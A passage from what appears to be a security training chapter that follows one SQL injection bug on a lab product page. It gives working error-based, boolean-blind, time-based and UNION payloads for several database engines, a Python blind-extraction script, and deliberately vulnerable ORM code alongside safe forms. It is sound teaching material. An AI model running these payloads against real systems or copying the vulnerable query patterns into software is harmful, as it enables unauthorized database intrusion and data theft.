# SQL Injection, Step by Step: One Bug, From First Suspicion to Proper Fix

*You are here: Library ▸ Web Application ▸ Injection — up to the [Injection index](README.md) · [Web branch](../README.md) · [Library front door](../../README.md)*
**Level:** <kbd>Going deeper</kbd> — assumes the trunk foundations (Library chapters 01–03); every new term is still explained at first use.

```mermaid
flowchart LR
    A["Library"] --> B["Web Application"]
    B --> C["Injection"]
    C --> D["SQL Injection, Step by Step"]
```


This chapter follows one small bug on one ordinary page, all the way from "something looks odd here" to "here is the fix, and here is how we proved the fix works." The page is a product lookup: you type a product number, the site shows you that product. Nothing dramatic. And yet, underneath, the site is asking its database a question — and the way it builds that question decides whether a visitor can quietly rewrite the question itself. By the end you will understand, from the database's own point of view, how that rewriting happens, how a careful tester discovers it without causing harm, how they work out what the database is willing to reveal, how the same bug shows up when you read code instead of poking a website, and how it is fixed properly — not papered over, fixed.

> [!NOTE]
> **At a glance:** One product-lookup page glues visitor text into a SQL sentence — this chapter proves it with a quote, a true/false oracle, and the error, boolean, and timing channels, finds the same pattern in code, and fixes it by separating the sentence from the values.
> - Proof starts with a baseline, one quote mark, and a true/false pair that turns the page into an oracle.
> - Channels: errors read values aloud; boolean and timing channels answer one bit at a time; UNION returns whole rows.
> - The fix is parameterization — grammar fixed before values arrive — proven by a retest that replays every probe.


**Before you start:** you need the trunk foundations first — [01 · How the web works](../../01-foundations-how-the-web-works.md) and chapters 02 and 03 in the same Library root folder, which cover how a browser request reaches a server and comes back as a response. If words like "request," "parameter," and "server" still feel shaky, climb the trunk first; this chapter builds on those ideas and explains everything newer as it arrives. You also need one thing that is not knowledge at all: permission. Everything in this chapter is written for systems you own or systems you are explicitly authorized to test, with the permission written down before the first probe is sent. That gate is not decoration, and the first section below explains exactly what it means.

**The full reference:** this chapter is the guided walk; the complete, dense reference it is drawn from — every engine, every channel, every edge case — is the skill file: [Arsenal/web/offensive-sqli/SKILL.md](../../../Arsenal/web/offensive-sqli/SKILL.md). When this chapter simplifies the route, the skill is where the full map lives.

## First, the permission gate — in plain words

> **The big idea:** Testing counts as testing only when someone with the right to say yes has said yes, in writing, about specific systems, for a specific window of time.

Before any technique, there is a rule that decides whether the technique is testing or trespassing.

> [!CAUTION]
> **The gate:** Testing, in the sense used here, means this: someone who has the right to say yes has said yes, in writing, about specific systems, for a specific window of time, and you work inside what they said.

That written record — the reference this book's skill calls the <mark>scope record</mark> — captures, at minimum:

| Field | What to record |
|---|---|
| Target | Hostnames, base URLs, applications, and API versions in scope |
| Scope | Included paths, parameters, accounts, tenants, and environments |
| Exclusions | Endpoints, data sets, third parties, and actions explicitly out of scope |
| Permission | Engagement name, authorizer, date window, and rules of engagement reference |
| Accounts | Test accounts, roles, and tenant IDs supplied for the assessment |
| Data limits | Maximum rows, proof depth, and prohibited data categories |
| Rate limits | Request-rate ceiling, concurrency ceiling, and quiet hours if any |
| Stop conditions | Errors, latency, lockouts, or business impact that require pausing |
| Contacts | Technical and escalation contacts for suspected impact |

Why so much paperwork for what looks like typing a quote mark into a box?

Because the difference between a security test and an incident is rarely the keystrokes. It is whether anyone agreed to them, and whether you stopped at the agreed depth.

The working rules that follow from the gate, in everyday language:

- Test only the systems, accounts, and data named in the record. Nothing else, not even "just to check."
- Prefer a staging system or a dedicated test tenant — a copy or a playground area that behaves like the real thing — when it mirrors the real logic.
- Use test records you own first. If a proof truly needs data, use the smallest sample that proves the point.
- Never run destructive statements. No dropping, truncating, deleting, updating, or inserting against real production data as a way of proving something.
- Never treat bulk extraction, credential dumping, or reading and writing files on the database host as a default step. If an engagement ever authorizes a deeper proof, that authorization is recorded separately, before it happens.
- Respect availability. If timing tests start slowing the system for other people, stop and report what you observed instead of pushing.
- If a system outside the agreed scope answers a probe, stop, keep the evidence, and tell the authorizer before doing anything else.
- If you stumble across real personal data, treat it as sensitive: take as little as possible, redact it in reports, and handle it under the engagement's data rules.

Keep those rules in mind through every step below. They are why the story that follows stops, again and again, at <mark>proof depth</mark> — the smallest demonstration that settles the question — instead of wandering further just because it could.

## The one idea everything else stands on

> **The big idea:** Everything in this chapter is a variation on one question: who gets to write that sentence?

From the foundations you already know the shape of a visit: your browser sends a request, a server program reads it, does some work, and sends a response back.

The load-bearing idea for this chapter is where the "work" happens for most real websites: in a *database*.

A database is, in plain terms, the server's organized memory. Products, users, orders, and settings live there in tables — think of a table as a spreadsheet with named columns and one row per item. When the product page needs to show product number 1, the server program does not already know that product. It *asks* the database for it.

The asking is done in a language called SQL (Structured Query Language). You do not need to speak SQL fluently for this chapter; every statement is translated as it appears. You only need to see that a SQL statement is a sentence the database takes literally and obeys exactly.

Here is the kind of sentence our product page needs, in words first:

> "From the products table, give me every column of the row whose
> product number is 1."

And here is that same sentence in SQL:

```sql
SELECT * FROM products WHERE id = 1;
```

Read it left to right: `SELECT *` means "give me all the columns," `FROM products` names the table, and `WHERE id = 1` is the condition — only rows whose `id` column equals 1.

> Everything in this chapter is a variation on one question: *who gets to write that sentence?* If the answer is "only the programmer," the page is safe. If a visitor's typing can become part of the sentence, the visitor is, in a small but real way, co-authoring instructions to the database. That co-authorship is SQL injection.

## The vulnerable pattern, seen from the database's chair

> **The big idea:** The database obeys the sentence it actually received — it cannot tell which characters were data and which were grammar.

Sit, for a moment, where the database sits.

The database receives a finished sentence of SQL text. It does not receive the programmer's intentions. It does not know which characters were typed by a visitor and which were written by the developer months ago. It parses — reads and interprets — the whole sentence as one piece of language, and it obeys the sentence it actually received.

Now watch how our page builds its sentence in the unsafe way.

The programmer wants the product number to come from the request. The request carries it as a <mark>parameter</mark> — a named value riding along with the request, here visible in the address itself as `id=1`. The unsafe habit, found in real code in every era of web programming, is to build the SQL sentence by gluing text together: take a fixed piece of SQL, stick the visitor's value into the middle, then add the rest.

In words, the program does this:

> "Take the text `SELECT * FROM products WHERE id = '` — then glue on
> whatever the visitor sent as `id` — then glue on a closing `'`."

When the visitor sends the honest value `1`, the glued sentence is the one you saw above, and life is normal.

But notice what the glue cannot do: it cannot tell the difference between *data* (a value the sentence is about) and *code* (the sentence's own grammar — its keywords, quotes, and operators). In the finished text, there is no fence between them. A quote mark typed by the visitor is the same character as a quote mark the programmer used to open and close the value.

So when a visitor sends a value containing a quote, the database does not think "the visitor typed a stray punctuation mark." It thinks the string — the quoted piece of text — has *ended*, because that is what a quote means in its grammar. Whatever follows the quote is read as more grammar: more conditions, more instructions.

That is the whole vulnerability, stated plainly:

- The program built a sentence by gluing untrusted text into it.
- The database obeyed the sentence it received, grammar and all.
- Therefore the visitor could change what the sentence *does*, not just what it is *about*.

```diff
- The database knows which characters the visitor typed and treats them as data
+ The database receives one finished sentence and obeys its grammar, whoever typed the characters
```


> [!TIP]
> Hold onto the database's point of view. Every discovery step below is just a tester asking, politely and in tiny increments: "Was my text treated as data, or did some of it get read as grammar?"

```mermaid
flowchart TD
    A["1 · Map the surface, take a baseline"]
    B["2 · First probe: one quote mark"]
    C["3 · True and false: build the oracle"]
    D["4 · Error channel: the database complains"]
    E["5 · Boolean channel: answers in behaviour"]
    F["6 · Timing channel: answers in delay"]
    G["7 · UNION: ask for a whole row"]
    H["8 · Find it by reading code"]
    I["9 · The proper fix"]
    J["10 · Retest: prove the fix"]
    A --> B
    B --> C
    C --> D
    C --> E
    C --> F
    D --> G
    E --> G
    F --> G
    G --> H
    H --> I
    I --> J
```

## Step 1 — Map the surface and take a clean baseline

> **The big idea:** A change is only visible against a recorded normal — without a baseline, every observation is a guess about what normal would have looked like.

Good testing starts boring, on purpose.

The operator — the authorized tester working through this story — first walks the application the way a normal visitor would and lists every place where the site reads or writes stored data: search boxes, detail pages, lists, filters, sort controls, pagination, exports, imports, login forms, and reporting pages.

For each place, they list every <mark>input vector</mark>: every route by which a visitor's value can travel — the query string in the address, form fields, JSON fields (values inside the structured text format APIs use), headers and cookies (the small labels a browser attaches to requests), and path segments (pieces of the address itself).

For each input they note what kind of value it expects: a whole number, a short code, a date, a choice from a fixed list, or free text. And — this is the part beginners skip and professionals never do — they capture a <mark>baseline</mark>: one clean, honest request and its full response, recorded with its status code, its length, its timing, and the key markers in its body.

> [!TIP]
> Why the baseline matters is simple. Every later claim in this story is a comparison: "the response *changed* when I changed one thing." A change is only visible against a recorded normal. Without a baseline, every observation is a guess about what normal would have looked like.

The operator also forms an early, humble guess about which <mark>database engine</mark> — which vendor's database software, such as MySQL, PostgreSQL, Microsoft SQL Server, Oracle, or SQLite — sits behind the page, based on headers, error pages, and technology signals. A guess is labelled a guess. Engines differ in grammar details, and later steps will confirm or correct this one; nothing is built on it yet.

> [!TIP]
> Priorities, at this stage, are practical: unauthenticated pages before pages that need a login, simple ID lookups and search before obscure reporting corners, and inputs that look loosely checked before inputs that look strongly typed.

Our story now narrows to the one page we follow throughout: the product lookup, whose honest request looks like this:

```http
GET /product?id=1 HTTP/1.1
Host: sqli-lab.local
```

The baseline response shows the product. Status normal, length noted, timing noted. The operator writes it all down. Now — and only now — does anything unusual get sent.

## Step 2 — The first probe: one quote mark, and what it can tell you

> **The big idea:** One error is a lead, not a finding — each new probe rules out one innocent explanation.

The first probe is almost embarrassingly small: a single quote, <kbd>'</kbd>.

```http
GET /product?id=1' HTTP/1.1
Host: sqli-lab.local
```

Why a quote? Because of the database's chair. If the visitor's value is glued inside a quoted string in the SQL sentence, one extra quote ends that string early and leaves the rest of the sentence grammatically broken — an unfinished sentence the database must complain about. If, instead, the value is handled safely as pure data, the quote is just an odd character in a product number, and the page behaves accordingly.

On the page in our story, the answer comes back as an error — and not just any error. The response carries the database's own complaint:

> `You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version`

That sentence is a fingerprint. It is unique to the MySQL family of databases (MySQL and its close relative MariaDB). In one step, the operator has learned two things: the input very likely reaches the SQL sentence as grammar, and the engine on the other side is probably MySQL.

> [!WARNING]
> Notice the discipline, though. One error is a *lead*, not a finding. Error pages can be imitated, inputs can be rejected for unrelated reasons, and a single 500 response proves nothing by itself. The skill this chapter follows is blunt about it: a scanner alert alone is a lead, not a finding. So the operator keeps asking smaller, sharper questions.

```diff
- A scanner alert or a single 500 error proves an injection finding
+ A lead becomes a finding only when balanced probes rule out the innocent explanations
```


The next probes are <mark>balanced probes</mark> — inputs designed to restore the sentence's grammar if the quote really is breaking it:

- A quote followed by a comment sequence, which tells the database "ignore the rest of this line," tidying away the leftover fragment.
- A doubled quote pair, which in SQL grammar can mean "a quote inside the string" rather than "the string ends here."

If the lone quote breaks the page but the balanced forms restore normal behaviour, the explanation "the application simply dislikes quotes" gets weaker and the explanation "my text is entering the grammar" gets stronger. That is what careful differential testing means: each new request rules out one innocent explanation.

In a numeric context — a parameter like ours, which expects a number and may not be quoted at all — the equivalent probes are arithmetic. Send the value itself; then send an expression that *evaluates to* the same value; then send an expression that evaluates to a different value. If the page returns the same product for the first two and a different (or empty) result for the third, the database is doing maths on visitor text. Data does not get evaluated. Grammar does.

One input changes at a time. Method, headers, session, and every other input stay constant, so any difference can be blamed on the one thing that changed. Every anomaly is recorded with its exact request — including intermittent ones, which often mean the site is served by several machines and only some of them behave this way.

## Step 3 — True and false: teaching the page to answer yes or no

> **The big idea:** The page becomes an oracle when the row appears exactly when your condition is true and vanishes exactly when it is false.

The most important pair of probes in this whole chapter contains no error at all.

The operator appends a condition that is always true, and then the same shape with a condition that is always false. On our MySQL page, one elegant version uses a <mark>version comment</mark> — a piece of grammar only MySQL executes, written `/*!50000 ... */`, whose contents run only on MySQL version 5.0.0 and later and are treated as an inert comment by every other engine:

```http
GET /product?id=1/*!50000%20AND%201=1*/ HTTP/1.1
Host: sqli-lab.local
```

Expected: the normal product row returns, because the version comment executed and the condition is true. Replacing `1=1` with `1=2` should remove the row.

Pause on why this pair is stronger evidence than the error was.

Error text can be faked by a custom error page. A version comment cannot: no other engine runs it, and no innocent input-validation rule produces "the row appears exactly when the condition is true and vanishes exactly when it is false, through a MySQL-only construct." The page has become an <mark>oracle</mark> — a source that answers yes/no questions — and the answer is controlled by the tester's condition.

This is also the moment the operator starts using the vocabulary of <mark>channels</mark>: the routes by which information comes back.

- An **<mark>in-band</mark>** channel returns the answer in the normal response — either as an error message or as data rendered on the page.
- A **<mark>blind</mark>** channel returns no data and no error, only a difference: this response versus that one, or fast versus slow.
- An **<mark>out-of-band</mark>** channel makes the database itself reach out to infrastructure the tester controls, such as a listening server that records a lookup.

Before claiming any channel, the operator confirms it properly:

1. Reproduce the anomaly at least twice.
2. Run a <mark>negative control</mark>: a harmless input of similar shape and length must not produce the signal. If everything produces the signal, the signal means nothing.
3. Run a *graded control* where possible: two different true conditions and two different false conditions should sort consistently.
4. Decide the minimum proof the report needs — and stop expanding once that proof is stable.

That last point is the permission gate speaking again. The goal is a complete finding, and a finding is complete when the injection point, the context, the channel, the engine, and a reproducible difference are all recorded. It is not "everything the database could possibly give up." Those are different goals, and only the first one was authorized.

```mermaid
flowchart TD
    A["Send a condition you control"]
    B{"Does the row appear?"}
    C["Condition read as true"]
    D["Condition read as false"]
    E["Make the condition ask about one unseen value"]
    F["Record the answer, halve the range, ask again"]
    A --> B
    B -->|"yes"| C
    B -->|"no"| D
    C --> E
    D --> E
    E --> F
    F -->|"range not yet closed"| A
```


## Step 4 — When the database complains out loud: error-based reasoning

> **The big idea:** Write grammar that deliberately causes an error, and the database reads the value you asked about aloud while complaining.

Some applications make the tester's job easier by showing the database's error messages to the visitor. That is itself a design flaw worth reporting — error detail belongs in server logs, not in responses — but while it exists, it is a channel, and thinking through it teaches you how extraction really works.

The reasoning goes like this. If my text becomes grammar, then I can write grammar that deliberately causes an error — and, cleverly, an error whose *message includes a value I chose to ask about*. The database then reads the value aloud while complaining.

On MySQL, the classic vehicle is a function that expects a particular kind of input — an XML path, in this case — and objects, by name, to what it finds. `EXTRACTVALUE` takes a value and an XML path expression; if the path is malformed, the error message quotes the malformed path. So the operator builds a path that contains the answer to a question:

```sql
1 AND EXTRACTVALUE(1, CONCAT(0x7e, VERSION(), 0x7e))
```

Translate the pieces. `VERSION()` asks the database for its own version string. `CONCAT(...)` glues pieces of text together; `0x7e` is the character `~` written as a hexadecimal number — a marker chosen because hex avoids quote-escaping problems in a context already full of quotes. The whole expression says: "build a path consisting of a tilde, the version, and another tilde, and hand it to a function that will reject it."

The engine raises an error like `XPATH syntax error: '~8.0.36~'` — and there, between the tildes, sits the version string. The tester asked a question and the complaint carried the answer.

A sibling function does the same job through a different door, which matters when a filter blocks one function name but not the other:

```sql
1 AND UPDATEXML(1, CONCAT(0x7e, (SELECT DATABASE()), 0x7e), 1)
```

This time the value smuggled into the error is `DATABASE()` — the name of the database the page is currently using. A third vehicle uses a pair of functions meant for comparing replication identifiers, which reject ordinary text and quote it while doing so:

```sql
1 AND GTID_SUBSET(CONCAT(0x7e, VERSION(), 0x7e), 1)
```

And an older trick, still found on long-lived installations, forces an arithmetic overflow whose error leaks a subquery's result:

```sql
1 AND EXP(~(SELECT * FROM (SELECT VERSION())x))
```

On modern MySQL that last one returns a clean error with no value — which the operator records as *version information*, not as failure: "this door is closed on this engine version" is a fact worth having.

Working rules for this channel, each with its reason:

- **Cap the value.** Error messages truncate — they cut off after a fixed length. Extract a slice, for example with `SUBSTRING(VERSION(),1,31)`, so the proof fits inside the visible part of the message instead of being silently cut.
- **Learn the length first.** Ask how long the value is before asking for its characters, so a truncated read is never mistaken for the whole value.
- **One function per request.** If two error tricks ride in one request and the page errors, you cannot tell which one fired.
- **Record the full error, verbatim, including its number.** MySQL error 1064 is syntax, 1146 is a missing table, 1045 is access denied, 1241 is a shape mismatch between operands. The number is evidence a developer can act on; a paraphrase is not.

Two honest limits belong here. First, other engines speak differently: PostgreSQL, for instance, has no `EXTRACTVALUE` trick, but its strict typing gives a cousin of the same idea — forcing a value into a type it cannot fit makes the error quote the value:

```sql
1 AND 1=CAST((SELECT VERSION()) AS int)
```

The reply — `invalid input syntax for type integer: "PostgreSQL 15.4 on x86_64-pc-linux-gnu..."` — again reads a value aloud inside a complaint. Second, an application may hide error text behind a custom error page while keeping the status and length differences. That does not end the story; it demotes the channel from error-based to blind, which is where we go next.

> [!IMPORTANT]
> And notice what the operator extracted: a version string and a database name. *Metadata* — facts about the system, not the system's contents. That restraint is deliberate and it is the standard for the whole chapter.

## Step 5 — When the page says nothing: boolean-blind reasoning

> **The big idea:** You never see the value itself — only the shadow it casts on the page's behaviour, one bit at a time.

Now imagine the error messages are switched off. The page either shows the product or shows nothing, and that is all you get. No data comes back directly, no complaint explains itself.

Can a question still be answered? Yes — one bit at a time, by watching which of the two behaviours the page chooses. This is <mark>boolean-blind</mark> injection: "boolean" because every answer is true-or-false, "blind" because you never see the value itself, only the shadow it casts on the page's behaviour.

The thinking is the heart of it, so take it slowly.

You already have an oracle from Step 3: a condition you control decides whether the row appears. Now make the condition *about a value you cannot see*. For example: "the condition is true exactly when the first character of the database name has a character code greater than 64." Character codes are just numbers assigned to characters — the scheme is called ASCII — so every character can be hunted by asking greater-than questions.

Against the lab target's engine, the questions look like this:

```sql
1 AND ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 64
1 AND ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 96
1 AND ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 112
```

`SUBSTRING(...,1,1)` takes the first character; `ASCII(...)` turns it into its code; the comparison asks whether that code is above a threshold. Each answer halves the remaining range. Seven comparisons pin down any printable character — the printable range is 95 values, and 2⁷ is 128 — which is why this is called <mark>binary search</mark>: you are not guessing letters, you are cutting a range of numbers in half, again and again.

Before hunting characters, the operator hunts the length the same way, so the work is bounded and planned:

```sql
1 AND LENGTH((SELECT DATABASE())) > 8
1 AND LENGTH((SELECT DATABASE())) > 4
1 AND LENGTH((SELECT DATABASE())) > 6
```

There is a second hunting style, worth understanding because it fails more gracefully. Instead of searching a range, ask about each *bit* — each individual 0-or-1 digit — of the character's code, using the bitwise AND operator `&`, which tests whether a particular bit is set:

```sql
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 1) = 1
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 2) = 2
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 4) = 4
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 8) = 8
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 16) = 16
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 32) = 32
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 64) = 64
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 128) = 128
```

Eight questions per character, always — never more, never fewer. That fixed cost has two practical virtues: the eight questions are independent, so they can be asked in parallel when the scope record permits it; and if one answer is corrupted by a hiccup, only one bit is wrong, and re-asking that one question repairs it. Choosing between them is judgement, not ritual:

| Approach | Questions per character | Where it wins |
|---|---|---|
| Binary search | About seven, halving the range each time | Cheaper on a quiet, serial connection |
| Bit-wise | Exactly eight, always | Sturdier on a noisy connection; one corrupted answer costs one bit |


> [!TIP]
> Often, though, the cleverest move is not hunting characters at all. Real names come from small vocabularies. A handful of membership questions can replace a long extraction:

```sql
1 AND (SELECT DATABASE()) IN ('labshop','shop','store','app','prod','production')
1 AND (SELECT DATABASE()) LIKE 'lab%'
```

If the report only needs to *identify* the current database, one true membership answer proves it. Always ask whether the report needs the value, or only a verified claim about the value.

Blind work collapses without discipline, so the operator keeps these habits:

- **Verify every inferred character a second way** before recording it. Blind inference without verification manufactures false findings.
- **Classify responses by more than length** — status, a length bucket, and one body marker together — because page furniture like timestamps and tokens makes raw lengths wobble.
- **Watch the controls.** Every so often, re-ask a question whose answer you already know. If a known-true suddenly reads false, the oracle has gone unstable — session expiry, rate limiting, a filter waking up — and the run stops instead of recording noise as data.
- **Log every question and answer.** The log is both the audit trail the scope record demands and the only way to re-check an inference without re-running hundreds of requests.
- **Rate-limit yourself.** Blind extraction is request-heavy. The volume is agreed in advance and stayed well under.
- **Stop at proof depth.** A version prefix, a database name, one test-record field: typically tens of characters. A run heading toward tens of thousands of requests has left proof territory and needs fresh authorization.

The skill carries a complete, rate-limited inference loop in Python that embodies exactly these habits — controls before and during the run, a hard length cap, a pause between requests, and extraction limited to one metadata value:

```python
import requests, time, sys

BASE = "http://sqli-lab.local/product"
TRUE_MARKER = "Lab Widget"          # text present only when the row returns
session = requests.Session()

def ask(condition):
    # condition is a MySQL boolean expression over the injected id parameter
    r = session.get(BASE, params={"id": f"1 AND ({condition})"}, timeout=10)
    return TRUE_MARKER in r.text

def control_check():
    if not ask("1=1") or ask("1=2"):
        print("oracle unstable: control flipped, aborting", file=sys.stderr)
        sys.exit(1)

def extract(expr, max_len=32):
    # length by binary search
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if ask(f"LENGTH(({expr})) >= {mid}"):
            lo = mid
        else:
            hi = mid - 1
    length = lo
    out = []
    for pos in range(1, length + 1):
        code = 0
        for bit in (1, 2, 4, 8, 16, 32, 64):
            if ask(f"(ASCII(SUBSTRING(({expr}),{pos},1)) & {bit}) = {bit}"):
                code |= bit
            time.sleep(0.2)          # rate discipline: stay well under scope ceiling
        out.append(chr(code))
        if pos % 5 == 0:
            control_check()
    return "".join(out)

control_check()
print(extract("SELECT DATABASE()"))
```

Read the script as the habits, written down: ask one question, trust the marker, check the controls, sleep, and stop at one value.

## Step 6 — When even the shadow disappears: time-based reasoning

> **The big idea:** Make the database wait only when the condition is true, and the clock becomes the oracle.

Sometimes the page gives nothing at all: same status, same body, whether your condition is true or false. One channel remains — *time*.

The idea is to make the database wait, but only when the condition is true. If "true" answers arrive noticeably later than "false" answers, the clock becomes the oracle. On MySQL, the conditional wait looks like this:

```sql
1 AND IF(ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 100, SLEEP(2), 0)
```

In words: "if the first character's code is above 100, sleep for two seconds; otherwise, do nothing." The other engines in the skill speak their own dialects of the same sentence. PostgreSQL:

```sql
1 AND 1=(SELECT CASE WHEN (SELECT current_user='pgapp')
                      THEN (SELECT 1 FROM pg_sleep(2)) ELSE 0 END)
```

SQL Server, where the wait is a separate statement and therefore needs the driver to allow <mark>stacked statements</mark> — more than one statement in a single submission, a property of the driver as much as the engine:

```sql
1; IF (SELECT DB_NAME())='ReportDB' WAITFOR DELAY '0:0:2'--
```

A timing claim is a *measurement* claim, and it stands or falls on calibration. The protocol the skill prescribes:

1. Collect at least twenty baseline samples of the unmodified request, at the same time of day and through the same network path. Record each latency; do not average the distribution away.
2. Compute the median and the 95th percentile — the value that 95% of samples fall under. On shared hosting the 95th percentile commonly sits at two to three times the median.
3. Choose a delay that stands clearly above the jitter: at least three times the spread above the median. If the median is 120 ms and the 95th percentile is 300 ms, a two-second delay is unambiguous and a 500 ms delay is not.
4. Send the delay payload with a *false* condition and confirm no delay occurs — proving the wait is conditional, not a side effect of the payload's size or shape.
5. Rotate true, false, and baseline requests, five rounds minimum, and report the medians per class — never a single best sample.
6. If any false or baseline sample crosses half the delay value, the channel is too noisy at that delay: raise the delay once, or abandon the timing channel and say so.

> [!WARNING]
> The traps that manufacture false findings here are worth naming, because every one of them has fooled someone: a cold connection or a fresh TLS handshake (the encrypted-connection setup from the foundations) making the first request slow; a client silently retrying a slow request and doubling the observed time; the true branch being cached, making later true samples fast; and another tenant's batch job on the same machine, indistinguishable from your delay in a single sample. Rotation and repetition are the only defences — which is why the protocol demands rounds, not samples.

One engine-specific caution from the skill: MySQL's `SLEEP` inside a query that returns many rows sleeps *per row*, so a "two-second" delay can multiply. Pin the row count with the surrounding context — a single-ID lookup like ours — or the measurement is meaningless.

> [!IMPORTANT]
> And the standing rule, again: time-based proofs are the most disruptive blind channel. Prefer boolean or error oracles whenever they exist, use the smallest delay that clears the jitter — typically two to five seconds for a proof, never tens by default — and stop immediately if delays begin to queue up for other users.

## Step 7 — Asking for a whole row at once: what UNION really does

> **The big idea:** UNION stacks a second question's rows underneath the first — and the page renders them as if they belonged there.

So far the operator has coaxed out single values through errors and shadows. There is a more direct channel, and understanding it conceptually completes the picture of what injection *is*.

`UNION` is SQL's word for "stack the results of a second question underneath the results of the first." If the page takes the rows its question returns and renders them — prints them into the response — then a stacked second question's rows get rendered too, in the same places, as if they belonged there.

That is the whole trick. The rest is fitting the shape.

A UNION only works if both questions return the same number of columns with compatible kinds of values. So the operator first discovers the column count, by stacking a question made of empty placeholders — `NULL`, SQL's word for "no value, of no particular kind" — and adding one placeholder at a time until the error disappears:

```sql
-1 UNION SELECT NULL#
-1 UNION SELECT NULL,NULL#
-1 UNION SELECT NULL,NULL,NULL#
-1 UNION SELECT NULL,NULL,NULL,NULL#
```

The `-1` is a product number that does not exist, so the original question returns nothing and only the stacked rows can render. The `#` is MySQL's comment marker, tidying away whatever the original sentence had after the injection point. On our page, the third request succeeds: the product query has three columns.

Next, the operator learns *which* of those columns actually get printed on the page, and in what kind of field, by placing a unique marker in one position at a time:

```sql
-1 UNION SELECT 111, 'muse-marker-7f3a', 333#
```

Whichever position shows `muse-marker-7f3a` in the response is a string-displaying position. Then the proof value goes in that seat:

```sql
-1 UNION SELECT 111, CONCAT(0x7e, VERSION(), 0x7e, DATABASE(), 0x7e, USER(), 0x7e), 333#
```

One response now carries the version, the current database, and the account the application connects as — `USER()`, for example `labapp@sqli-lab.local`. A subtlety worth recording: `CURRENT_USER()` returns the account used for privilege checks, which can differ from `USER()` when stored code runs with its owner's rights. The difference itself is reportable context, because privileges decide how much any of this matters.

When a page renders only the first row, many values can be collapsed into one field with `GROUP_CONCAT`, which joins rows together into a single string:

```sql
-1 UNION SELECT 111, GROUP_CONCAT(table_name SEPARATOR 0x2c), 333 FROM information_schema.tables WHERE table_schema = DATABASE()#
```

<mark>`information_schema`</mark> deserves a plain explanation: it is the database's own catalogue of itself — tables listing the tables, columns listing the columns — readable, in every engine in this chapter, for whatever the connected account is allowed to see. It is how an operator maps a database without touching its contents.

Honest cautions for this channel:

- MySQL is loosely typed in a UNION: a string marker in a number column usually still renders, because MySQL converts types instead of refusing. A rendering marker therefore proves the channel, not the original column's type. PostgreSQL and Oracle are strict — a type mismatch error there is *progress*, because it tells you the position is number-typed.
- If results are paginated or sorted after retrieval, stacked rows may land on a later page. Check counts and all pages before concluding failure.
- `GROUP_CONCAT` has a default length limit of 1024 bytes; a truncated list is a display limit, not the whole schema — and for a proof, the first few table names are enough.

The minimum metadata reads for a proof — and nothing beyond them without separate authorization — are these shapes:

```sql
SELECT schema_name FROM information_schema.schemata;
SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE();
SELECT column_name, column_type FROM information_schema.columns WHERE table_name = 'products';
SELECT user, host FROM mysql.user;
SELECT grantee, privilege_type FROM information_schema.user_privileges WHERE grantee = "'labapp'@'sqli-lab.local'";
```

An empty result from the catalogue usually means the account has no grants on that schema — not that the schema is empty. And a permission error on the user list is itself evidence about the privilege context: what the application's account *cannot* do bounds what this bug could ever reach, and an honest report says so.

> [!NOTE]
> A word on the remaining channel, out-of-band, for completeness: it makes the database initiate a network interaction — usually a DNS lookup, the address-book lookup of the internet — to infrastructure the tester controls, encoding at most a short synthetic marker. It is used only when every in-band and blind channel fails, only with listener infrastructure approved in the scope record, and a missing callback is recorded as *not observed*, never as *safe*: filtering, caching, and disabled features all suppress callbacks on perfectly vulnerable systems.

## Step 8 — Finding the same bug by reading: code review

> **The big idea:** For every escape-hatch hit, ask one question: does request data reach the string?

Everything so far attacked the page from outside. The same bug can be found from inside, by reading code — and code review explains *why* the page behaved as it did, which black-box testing alone cannot.

Modern applications rarely write raw SQL by hand for ordinary work. They use an <mark>ORM</mark> — an object-relational mapper, a library that turns "find the product with this name" in the programming language into SQL for you, and — for ordinary value bindings — binds those values safely. That is why classic injection survives not in the ORM's normal path but in its <mark>escape hatches</mark>: the features that let a developer hand the library a piece of raw SQL. Review means grepping — searching the codebase — for those hatches and tracing whether request data reaches them.

The skill works framework by framework. The pattern to recognize is always the same shape wearing different clothes.

In Java's Hibernate, the safe default binds a named parameter:

```java
Query<Product> q = session.createQuery(
    "from Product p where p.name = :name", Product.class);
q.setParameter("name", userInput);
```

The vulnerable forms glue text instead:

```java
// String concatenation into HQL — injectable in the name value
String hql = "from Product p where p.name = '" + userInput + "'";
session.createQuery(hql, Product.class).list();

// createNativeQuery with formatting — full SQL injection, not just HQL
session.createNativeQuery(
    String.format("SELECT * FROM products WHERE id = %s", id)).list();

// ORDER BY fragment supplied by the caller
session.createQuery("from Product p order by " + sortKey, Product.class).list();
```

In Python's Django, ordinary lookups are parameterized —

```python
Product.objects.filter(name=user_input)
```

— while the documented escape hatches are where trouble lives:

```python
# extra(where=...) with string formatting — the classic Django escape hatch
Product.objects.extra(where=[f"name = '{user_input}'"])

# extra() with params is safe; extra() with % formatting is not
Product.objects.extra(where=["name = %s"], params=[user_input])   # safe form

# RawSQL annotation expression built from input
from django.db.models.expressions import RawSQL
Product.objects.annotate(score=RawSQL(f"score + {boost}", ()))

# Model.objects.raw with formatting
Product.objects.raw(f"SELECT * FROM products WHERE id = {product_id}")

# cursor execution with formatting, bypassing the ORM entirely
from django.db import connection
with connection.cursor() as cur:
    cur.execute(f"SELECT * FROM products WHERE name = '{user_input}'")
```

In Ruby on Rails, hash conditions and bind variables are the safe forms —

```ruby
Product.where(name: user_input)
Product.where("name = ?", user_input)
Product.where("name = :name", name: user_input)
```

— and interpolation is the tell:

```ruby
Product.where("name = '#{user_input}'")                 # interpolation
Product.where("name = " + user_input)
Product.order(user_input)                               # raw ORDER BY string
Product.order("#{params[:sort]} #{params[:direction]}") # the textbook Rails sort bug
Product.select(user_input)                              # identifier/list injection
Product.where(id: params[:ids].join(","))               # usually coerced; check the type path
